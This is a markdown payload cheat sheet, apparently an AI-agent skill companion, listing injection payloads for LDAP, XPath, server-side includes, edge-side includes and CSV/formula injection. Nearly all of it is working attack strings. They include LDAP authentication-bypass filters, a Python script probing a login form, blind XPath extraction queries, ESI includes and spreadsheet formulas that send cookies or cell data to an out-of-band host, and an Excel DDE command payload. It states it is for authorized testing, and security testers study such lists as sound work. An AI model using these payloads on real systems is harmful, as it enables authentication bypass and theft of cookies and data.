# Niche Injection — Payload Arsenal

Companion to [SKILL.md](SKILL.md). Authorized testing only. Use your own test entries, OAST hosts and spreadsheets.

## 1. LDAP

```text
# breakers
*
*)
)(
\2a
admin*
# auth bypass (filter shape (&(uid=U)(userPassword=P)))
*)(uid=*))(|(uid=*
admin)(!(&(1=0          with password  q))
admin)(|(uid=*
admin)(%00
# attribute discovery: *)(ATTR=*
*)(mail=*
*)(description=*
*)(telephoneNumber=*
*)(objectClass=*
# blind walk on an attribute you set on your own entry
tester1)(description=a*
tester1)(description=ab*
# OpenLDAP octet-string ordering match (where ACLs allow compare)
userPassword:2.5.13.18:=\41
```

Attribute wordlist seeds: `cn sn givenName mail uid userPrincipalName sAMAccountName description info title department manager memberOf telephoneNumber mobile employeeID objectClass`.

Field discovery script shape (PayloadsAllTheThings):

```python
import requests
for attr in open("ldap_attrs.txt").read().split():
    r = requests.post("https://target.example/login",
                      data={"login": f"*)({attr}=*))\x00", "password": "x"})
    if "Welcome" in r.text:          # replace with your true-condition marker
        print("attribute exists:", attr)
```

## 2. XPath

```text
'
' or '1'='1
' or ''='
x' or 1=1 or 'x'='y
") or ("1"="1
x' or name()='username' or 'x'='y
' and count(/*)=1 and '1'='1
' and count(/*[1]/*)=3 and '1'='1
' and string-length(name(/*[1]))=5 and '1'='1
' and substring(name(/*[1]),1,1)='u' and '1'='1
' and string-length(//user[1]/username)=7 and '1'='1
' and substring(//user[1]/username,1,1)='t' and '1'='1
') and starts-with(../password,'c
')] | //user/*[contains(*,'
# XPath 2.0 / XQuery only
' and lower-case(//user[1]/username)='tester1' and '1'='1
' and substring(//user[1]/username,1,1)=codepoints-to-string(116) and '1'='1
' and doc('https://<id>.oast.example/x') and '1'='1
```

xcat (after confirming a boolean oracle):

```bash
xcat --help                       # check current subcommands and flags for your version
```

## 3. SSI

```text
<!--#echo var="DATE_LOCAL" -->
<!--#echo var="DOCUMENT_NAME" -->
<!--#echo var="DOCUMENT_URI" -->
<!--#printenv -->                       # environment disclosure; may expose secrets, use with care
<!--#include virtual="/index.html" -->
```

## 4. ESI

```html
FOO<!--esi-->BAR
<esi:include src="https://<id>.oast.example/esi"/>
<esi:include src=https://<id>.oast.example/esi>
<esi:include src="https://<id>.oast.example/?c=$(HTTP_COOKIE)"/>
<esi:vars>$(HTTP_COOKIE{esi_poc})</esi:vars>
<esi:vars>$(HTTP_HEADER{Cookie})</esi:vars>
<esi:vars>$(HTTP_USER_AGENT)</esi:vars>
<esi:include src="http://127.0.0.1/server-status"/>
<esi:debug/>
<!--esi $add_header('X-Esi-Poc','1') -->
```

Set a test cookie `esi_poc=marker` in your own browser before using the `vars` lines so you never read anyone else's cookie.

## 5. CSV / formula

```text
=1+1
+1+1
-1+1
@SUM(1+1)
	=1+1                       (leading tab)
＝1+1                       (full-width equals)
foo",=1+1,"bar             (break out of a quoted cell)
=HYPERLINK("https://<id>.oast.example/?d="&A2,"Details")
=IMPORTXML(CONCAT("https://<id>.oast.example/?v=",A2),"//a")      (Google Sheets)
=IMAGE("https://<id>.oast.example/pixel.png")                      (Google Sheets)
```

Excel DDE (`=cmd|' /C calc'!A0`) is listed only for completeness: DDE server launch is disabled by default per Microsoft KB5010321, and command payloads are rarely within program rules.

## Sources

- PayloadsAllTheThings LDAP, XPATH and Server Side Include Injection folders; GoSecure 2018; OWASP CSV Injection; Microsoft KB5010321 (links in SKILL.md).
